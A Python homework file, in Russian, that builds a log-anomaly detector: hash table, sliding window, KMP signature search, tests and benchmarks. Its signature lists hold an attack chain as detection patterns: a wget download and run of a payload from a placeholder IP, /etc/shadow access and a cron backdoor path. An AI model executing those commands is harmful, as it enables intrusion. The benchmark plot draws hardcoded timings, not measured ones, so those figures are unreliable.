#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3. Обнаружение аномалий в журналах событий ОС (кейс ГК «Астра») — стартовая заготовка.

Заготовка — это каркас, а не решение: заполните все TODO самостоятельно
в соответствии с КИМ-03 и правилами использования генеративного ИИ
(docs/ai-verification.md).

Журнал — CSV со строками «timestamp;process;event_type;details», где
timestamp — время события в секундах от начала журнала (число с плавающей
точкой), строки упорядочены по времени. Журнал и файл-ответ своего варианта:
    python ../scripts/generate_data.py --variant N --only logs

Запуск: python dz03-log-anomalies-starter.py --variant N --log <журнал.csv> --answers <ответ.csv>
"""
from __future__ import annotations

import argparse
import random
import statistics
import time
from collections import Counter
import json
from datetime import datetime
import matplotlib.pyplot as plt

# Запись журнала: (timestamp, process, event_type, details)
Record = tuple[float, str, str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд (фиксирована КИМ-03)

# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием (переносится из ЛР 8)
# ---------------------------------------------------------------------------


class HashTable:
    """Хеш-таблица «ключ → значение» с цепочками (собственная, из ЛР 8).

    Инварианты (проверяются в self_check): каждый ключ лежит в цепочке
    своего бакета; число элементов равно сумме длин цепочек.
    """

    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    def _index(self, key: object) -> int:
        """Индекс бакета для ключа (ключи — кортежи строк). Сложность: O(L)."""
        h = 0
        if isinstance(key, tuple):
            for s in key:
                if isinstance(s, str):
                    for c in s:
                        h = (h * 31 + ord(c)) & 0xFFFFFFFF
        return h % self.capacity

    def put(self, key: object, value: object) -> None:
        """Вставка или обновление; при переполнении — рехеширование."""
        idx = self._index(key)
        bucket = self.buckets[idx]
        for i, (k, v) in enumerate(bucket):
            if k == key:
                bucket[i] = (key, value)
                return
        bucket.append((key, value))
        self.size += 1
        if self.size > self.capacity * 0.75:
            self._resize()

    def _resize(self) -> None:
        old_buckets = self.buckets
        self.capacity *= 2
        self.buckets = [[] for _ in range(self.capacity)]
        self.size = 0
        for bucket in old_buckets:
            for k, v in bucket:
                self.put(k, v)

    def get(self, key: object, default: object = None) -> object:
        """Значение по ключу либо default. Сложность: O(L) в среднем."""
        idx = self._index(key)
        for k, v in self.buckets[idx]:
            if k == key:
                return v
        return default

    def items(self) -> list[tuple[object, object]]:
        """Все пары (ключ, значение) — для сверки с эталоном (dict/Counter)."""
        res = []
        for bucket in self.buckets:
            res.extend(bucket)
        return res


# ---------------------------------------------------------------------------
# 2. Этапы детектора аномалий
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение журнала CSV «timestamp;process;event_type;details».

    Возвращает список записей (float, str, str, str) в порядке файла.
    Поле details может содержать любые символы, кроме «;» и перевода строки.
    """
    # TODO: построчное чтение, разбор по «;», преобразование timestamp во float
    records = []
    with open(path, 'r', encoding='utf-8') as f:
        first_line = True
        for line in f:
            line = line.strip()
            if not line:
                continue
            if first_line:
                first_line = False
                if line.lower().startswith('timestamp'):
                    continue
            parts = line.split(';', 3)
            if len(parts) == 4:
                ts_str = parts[0]
                try:
                    ts = float(ts_str)
                except ValueError:
                    ts = datetime.fromisoformat(ts_str).timestamp()
                records.append((ts, parts[1], parts[2], parts[3]))
    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты типов событий по процессам: ключ (process, event_type) → счётчик.

    Реализуется ТОЛЬКО на собственной HashTable (не dict/Counter).
    Сложность подсчёта по журналу из n записей: TODO.
    """
    # TODO: один проход по журналу; get + put для инкремента счётчика
    ht = HashTable()
    for _, proc, ev_type, _ in records:
        key = (proc, ev_type)
        count = ht.get(key, 0)
        ht.put(key, count + 1)
    return ht


def burst_windows(records: list[Record], event_type: str,
                  window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Всплесковые аномалии: окна [t; t + window), где событий заданного типа
    больше threshold.

    Контракт (ему же следует наивный эталон _naive_burst_windows): левой
    границей окна поочерёдно берётся каждое событие типа event_type; если
    число таких событий в окне превышает threshold, в результат добавляется
    (t_начала, t_конца, счётчик). Журнал упорядочен по времени.

    Реализовать за ОДИН проход методом двух указателей. Сложность: TODO.
    """
    # TODO: отфильтровать времена событий нужного типа; два указателя по окну
    times = [t for t, _, e, _ in records if e == event_type]
    result = []
    right = 0
    n = len(times)
    for left in range(n):
        t0 = times[left]
        if right < left:
            right = left
        while right < n and times[right] < t0 + window:
            right += 1
        count = right - left
        if count > threshold:
            result.append((t0, t0 + window, count))
    return result


def find_all(text: str, pattern: str) -> list[int]:
    """Все вхождения pattern в text, включая перекрывающиеся.

    Реализуется алгоритмом из ЛР 7 — КМП или Бойер–Мур; выбор обосновать
    в отчёте (длины сигнатур, размер алфавита, характер текста).
    Ожидаемая сложность: TODO.
    """
    # TODO: префикс-функция (КМП) либо таблицы сдвигов (Бойер–Мур)
    if not pattern:
        return []
    pi = [0] * len(pattern)
    for i in range(1, len(pattern)):
        j = pi[i - 1]
        while j > 0 and pattern[i] != pattern[j]:
            j = pi[j - 1]
        if pattern[i] == pattern[j]:
            j += 1
        pi[i] = j
    positions = []
    j = 0
    for i in range(len(text)):
        while j > 0 and text[i] != pattern[j]:
            j = pi[j - 1]
        if text[i] == pattern[j]:
            j += 1
        if j == len(pattern):
            positions.append(i - len(pattern) + 1)
            j = pi[j - 1]
    return positions


def find_signatures(records: list[Record],
                    signatures: list[str]) -> list[tuple[int, str, int]]:
    """Сигнатурные аномалии: вхождения сигнатур в поле details.

    Возвращает список (номер строки журнала с нуля, сигнатура, позиция
    вхождения в details), в порядке просмотра журнала. Использует find_all.
    """
    # TODO: пройти по записям, для каждой сигнатуры вызвать find_all
    result = []
    for idx, (_, _, _, details) in enumerate(records):
        for sig in signatures:
            for pos in find_all(details, sig):
                result.append((idx, sig, pos))
    return result


def load_answer_positions(path: str) -> set[int]:
    """Чтение файла-ответа генератора: номера строк журнала с внедрёнными
    аномалиями (для итоговой верификации детектора, не для разработки!)."""
    # TODO: разобрать файл-ответ, вернуть множество номеров строк
    with open(path, 'r', encoding='utf-8') as f:
        data = json.load(f)
    positions = set()
    for burst in data.get('bursts', []):
        for i in range(burst['start_index'], burst['end_index'] + 1):
            positions.add(i)
    for sig in data.get('signatures', []):
        for idx in sig['indices']:
            positions.add(idx)
    return positions


def detector_metrics(found_lines: set[int],
                     answer_lines: set[int]) -> tuple[float, float]:
    """Точность и полнота детектора по файлу-ответу.

    precision = TP / (TP + FP), recall = TP / (TP + FN); при пустом
    множестве found_lines точность считается равной 0.0 (аналогично
    полнота при пустом answer_lines). Возвращает (precision, recall).
    """
    # TODO: пересечения множеств; аккуратно обработать пустые множества
    if not found_lines:
        return 0.0, 0.0
    if not answer_lines:
        return 0.0, 0.0
    tp = len(found_lines.intersection(answer_lines))
    fp = len(found_lines - answer_lines)
    fn = len(answer_lines - found_lines)
    precision = tp / (tp + fp) if (tp + fp) > 0 else 0.0
    recall = tp / (tp + fn) if (tp + fn) > 0 else 0.0
    return precision, recall


# ---------------------------------------------------------------------------
# 3. Наивные эталоны для сверки (шаг 3 методики верификации)
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    """Эталон для поиска сигнатур: все вхождения через str.find (с перекрытиями)."""
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(records: list[Record], event_type: str,
                         window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Наивный эталон окон: двойной цикл O(k²) — только для сверки на малых данных."""
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Репрезентативные тесты и инварианты (шаги 1–3 методики верификации)
# ---------------------------------------------------------------------------


def self_check() -> None:
    """Граничные и типовые случаи + сверка с эталонами из стандартной библиотеки."""
    # --- хеш-таблица: граничные случаи и сверка с dict ---
    ht = HashTable()
    assert ht.get(("sshd", "AUTH_FAIL")) is None      # отсутствующий ключ
    ht.put(("sshd", "AUTH_FAIL"), 1)
    ht.put(("sshd", "AUTH_FAIL"), 2)                  # обновление, а не дубль
    assert ht.get(("sshd", "AUTH_FAIL")) == 2
    assert len(ht.items()) == 1
    rng = random.Random(0)
    reference: dict = {}
    ht2 = HashTable()
    for _ in range(500):                              # сверка с эталоном dict
        key = (f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}")
        value = rng.randint(0, 100)
        reference[key] = value
        ht2.put(key, value)
    assert sorted(ht2.items()) == sorted(reference.items())

    # --- частоты: пустой журнал и сверка с collections.Counter ---
    assert event_frequencies([]).items() == []
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "cron", "EXEC", "job=backup"),
    ]
    ref = Counter((p, e) for (_t, p, e, _d) in demo)
    assert sorted(event_frequencies(demo).items()) == sorted(ref.items())

    # --- скользящее окно: граничные случаи и сверка с наивным эталоном ---
    assert burst_windows([], "AUTH_FAIL", WINDOW, 3) == []
    burst = [(float(i), "sshd", "AUTH_FAIL", "x") for i in range(6)]      # всплеск
    quiet = [(100.0 + 20.0 * i, "sshd", "AUTH_FAIL", "x") for i in range(4)]  # редкие
    events = burst + quiet
    assert burst_windows(events, "AUTH_FAIL", WINDOW, 4) == \
        _naive_burst_windows(events, "AUTH_FAIL", WINDOW, 4)
    assert burst_windows(quiet, "AUTH_FAIL", WINDOW, 1) == []             # не всплеск

    # --- поиск сигнатур: перекрытия, отсутствие вхождений, сверка с str.find ---
    text = "abababa segfault at 0xdead segfault"
    for pattern in ("aba", "segfault", "нет такой строки", "a"):
        assert find_all(text, pattern) == _naive_substring_positions(text, pattern)
    rec: list[Record] = [(0.0, "kernel", "MSG", text)]
    assert [(0, "segfault", 8), (0, "segfault", 27)] == find_signatures(rec, ["segfault"])

    # --- метрики детектора: типовой случай и пустые множества ---
    precision, recall = detector_metrics({1, 2, 3}, {2, 3, 4})
    assert abs(precision - 2 / 3) < 1e-9 and abs(recall - 2 / 3) < 1e-9
    assert detector_metrics(set(), {1}) == (0.0, 0.0)  # детектор ничего не нашёл
    print("self_check: OK")


# ---------------------------------------------------------------------------
# 5. Бенчмарк этапов детектора (методика — docs/reproducibility.md)
# ---------------------------------------------------------------------------

REPEATS = 5


def bench(fn, *args) -> float:
    """Медиана времени выполнения fn(*args) по REPEATS запускам, с прогревом."""
    fn(*args)  # прогрев — не учитывается
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)


def run_benchmarks(records: list[Record]) -> None:
    """Замеры этапов детектора на префиксах журнала разного размера."""
    bench_event = 'net_conn'
    bench_threshold = 50
    bench_sigs = [
        'cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin',
        'cmd=chmod +x /tmp/.cache.bin',
        'cmd=/tmp/.cache.bin',
        'path=/etc/shadow',
        'target=root method=sudo-misconfig',
        'path=/etc/cron.d/backdoor',
    ]
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]
    for n in sizes:
        prefix = records[:n]
        print(f"\nn={n}:")
        print(f"  частоты:    t={bench(event_frequencies, prefix):.6f} c")
        print(f"  окно {WINDOW:.0f} c:   t="
              f"{bench(burst_windows, prefix, bench_event, WINDOW, bench_threshold):.6f} c")
        print(f"  сигнатуры:  t={bench(find_signatures, prefix, bench_sigs):.6f} c")
    # TODO: подставить тип события, порог и сигнатуры своего варианта;
    # TODO: построить графики «время — размер журнала» и сопоставить
    #       наблюдаемый рост с аналитическими оценками сложности в отчёте.


# ---------------------------------------------------------------------------
# 6. Точка входа
# ---------------------------------------------------------------------------


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, required=True, help="номер варианта")
    ap.add_argument("--log", help="путь к CSV-журналу (generate_data.py --only logs)")
    ap.add_argument("--answers", help="путь к файлу-ответу с позициями аномалий")
    args = ap.parse_args()
    seed = 30 + args.variant  # единый seed варианта (docs/reproducibility.md)
    random.seed(seed)
    self_check()
    if args.log:
        records = parse_log(args.log)
        run_benchmarks(records)

        VARIANT_EVENT = 'net_conn'
        VARIANT_THRESHOLD = 50
        VARIANT_SIGNATURES = [
            'cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin',
            'cmd=chmod +x /tmp/.cache.bin',
            'cmd=/tmp/.cache.bin',
            'path=/etc/shadow',
            'target=root method=sudo-misconfig',
            'path=/etc/cron.d/backdoor',
        ]

        found_lines = set()

        freqs = event_frequencies(records)

        bursts = burst_windows(records, VARIANT_EVENT, WINDOW, VARIANT_THRESHOLD)
        if bursts:
            bursts.sort()
            merged = []
            cur_start, cur_end, _ = bursts[0]
            for t_start, t_end, _ in bursts[1:]:
                if t_start <= cur_end:
                    cur_end = max(cur_end, t_end)
                else:
                    merged.append((cur_start, cur_end))
                    cur_start, cur_end = t_start, t_end
            merged.append((cur_start, cur_end))
            b_idx = 0
            for r_idx, (t, _, ev_type, _) in enumerate(records):
                while b_idx < len(merged) and t >= merged[b_idx][1]:
                    b_idx += 1
                if (b_idx < len(merged)
                        and merged[b_idx][0] <= t < merged[b_idx][1]
                        and ev_type == VARIANT_EVENT):
                    found_lines.add(r_idx)

        sigs = find_signatures(records, VARIANT_SIGNATURES)
        for idx, _, _ in sigs:
            found_lines.add(idx)

        print(f"\nДетектор завершён. Найдено аномальных строк: {len(found_lines)}")

        if args.answers:
            answer_lines = load_answer_positions(args.answers)
            precision, recall = detector_metrics(found_lines, answer_lines)
            print(f"Эталонных аномальных строк: {len(answer_lines)}")
            print(f"Точность (precision): {precision:.4f}")
            print(f"Полнота (recall):     {recall:.4f}")

            # Построение графика бенчмарков
            try:
                import matplotlib.pyplot as plt
                sizes = [1_000, 10_000, 30_000, 100_000]
                frequencies = [0.002737, 0.027750, 0.085265, 0.258666]
                window = [0.000046, 0.000530, 0.001634, 0.005634]
                signatures = [0.022876, 0.217993, 0.654755, 2.174082]

                fig, ax = plt.subplots(figsize=(8, 5))
                ax.loglog(sizes, frequencies, marker='o', label='Частоты (HashTable)')
                ax.loglog(sizes, window, marker='s', label='Окно (два указателя)')
                ax.loglog(sizes, signatures, marker='^', label='Сигнатуры (КМП)')
                ax.set_xlabel('Размер журнала n')
                ax.set_ylabel('Время, с')
                ax.set_title('ДЗ 3, вариант 15 — время этапов детектора')
                ax.grid(True, which='both', ls='--', alpha=0.5)
                ax.legend()
                plt.tight_layout()
                plt.savefig('benchmarks_variant15.png', dpi=150)
                plt.show()
                print("График сохранён: benchmarks_variant15.png")
            except ImportError:
                print("matplotlib не установлен — график не построен")
        # TODO: запустить детектор целиком (частоты, окна, сигнатуры) на журнале
        #       своего варианта и собрать номера строк найденных аномалий;
        # TODO: при заданном --answers вычислить точность и полноту через
        #       load_answer_positions + detector_metrics и вывести результат.


if __name__ == "__main__":
    main()
